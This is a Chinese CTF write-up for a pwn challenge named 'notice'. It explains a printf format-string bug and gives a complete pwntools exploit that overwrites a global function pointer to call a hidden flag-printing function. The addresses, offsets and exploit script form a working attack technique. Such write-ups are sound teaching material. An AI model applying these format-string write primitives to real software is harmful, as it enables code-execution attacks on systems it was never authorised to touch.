# notice — 格式化字符串覆写函数指针

> 班超 pwn 第一题　远程 `HOST:PORT`
> flag：`flag{***}`

---

## 1. 保护

```
Arch:     amd64-64-little
RELRO:    Partial RELRO    ← GOT 可写
Stack:    No canary
NX:       enabled
PIE:      No PIE (0x400000)
```

**Partial RELRO + No PIE = 可以直接改 GOT 或写全局函数指针，不需要泄露。**

---

## 2. 程序逻辑

`main` 伪代码（简化）：

```c
int main() {
    setvbuf(stdout, 0, 2, 0);
    setvbuf(stdin, 0, 2, 0);
    while (1) {
        puts("========================================");
        puts("        教务处 · 公告屏");
        puts("========================================");
        printf(&format);                 // 打印提示
        fflush(stdout);
        if (!fgets(msg, 256, stdin)) break;
        msg[strcspn(msg, "\n")] = 0;
        printf(&byte_4020B4);            // "留言内容："
        printf(msg);                     // ★★★ 格式化字符串漏洞
        puts(&byte_4020C4);
        notice_hook();                   // 全局函数指针，默认 show_status
    }
}
```

关键点：

1. `printf(msg)` —— 用户输入的 `msg` 被**直接当格式串**，没有 `"%s"` 保护；
2. `notice_hook` 是一个**全局函数指针**（地址 `0x404060`），初始化为 `show_status`（`0x40124a`），每轮循环末尾 `call rax` 调用它；
3. 后门 `print_flag`（`0x4011b6`）：`fopen("/flag.txt")` 后打印，**无任何调用者**。

---

## 3. 漏洞与利用

### 3.1 两个可利用目标

| 目标 | 地址 | 效果 |
|---|---|---|
| `notice_hook` 全局函数指针 | `0x404060` | 本轮 `call rax` **立即**执行 `print_flag` |
| `printf@GOT` | `0x4040b8` | 下一轮 `printf(&format)` 变成 `print_flag` |

选 `notice_hook` 更直接（同一轮就触发）。

### 3.2 格式化字符串偏移

64 位下 `printf` 的第 1~5 个可变参数在寄存器（rsi/rdx/rcx/r8/r9），**第 6 个参数才从栈上取**。`msg` 缓冲区正好在栈上 `printf` 的变参区起点，所以：

**偏移 = 6**（`AAAA%6$p` 能打印出 `0x41414141` 验证）

### 3.3 利用步骤

```python
p.sendline(fmtstr_payload(6, {0x404060: 0x4011b6}))
```

`fmtstr_payload` 自动生成类似：

```
<地址字节> %<值>c%<n>$hn ...
```

利用 `%hn`（2 字节）写入目标地址，把 `notice_hook` 从 `0x40124a` 改成 `0x4011b6`。

之后程序执行到 `call rax`：

```asm
mov  rax, cs:notice_hook   ; 我们改成了 print_flag
call rax                   ; → print_flag() → 打印 /flag.txt
```

---

## 4. 完整 exp（跑通）

```python
from pwn import *
context(arch='amd64', os='linux')

elf = ELF('./notice')
print_flag = elf.sym['print_flag']    # 0x4011b6
HOOK = 0x404060                       # notice_hook 全局函数指针

p = remote('HOST:PORT', 8095)    # 本地: process('./notice')

p.sendline(fmtstr_payload(6, {HOOK: print_flag}))
print(p.recvrepeat(2).decode('utf-8', 'replace'))
p.close()
```

实测输出（远端）：

```
flag{***}
```

本地验证（Kali 上 `/flag.txt` 存在时）：

```
flag{***}
```

---

## 5. 关键地址

| 符号 | 地址 |
|---|---|
| `print_flag` | `0x4011b6` |
| `show_status` | `0x40124a` |
| `notice_hook`（全局函数指针） | `0x404060` |
| `printf@GOT` | `0x4040b8` |
| 格式化字符串偏移 | `6` |

---

## 6. 踩坑

| 现象 | 原因 | 解决 |
|---|---|---|
| 输出一堆 `%p` 打印的地址 | `fmtstr_payload` 写入时 `%c` 会填充大量字符 | 正常，不影响，收尾 `recvrepeat` 过滤即可 |
| 找不到 `notice_hook` 符号 | 它是**全局变量**不是函数 | 在 `main` 汇编里看 `mov rax, cs:notice_hook` 交叉引用找到 `0x404060` |
| 改 `printf@GOT` 没反应 | 改完要等下一轮 `printf` 才触发 | 改 `notice_hook` 更快，本轮就触发 |
| `send` 后程序没反应 | 没有发换行，`fgets` 会一直等 | 用 `sendline` |
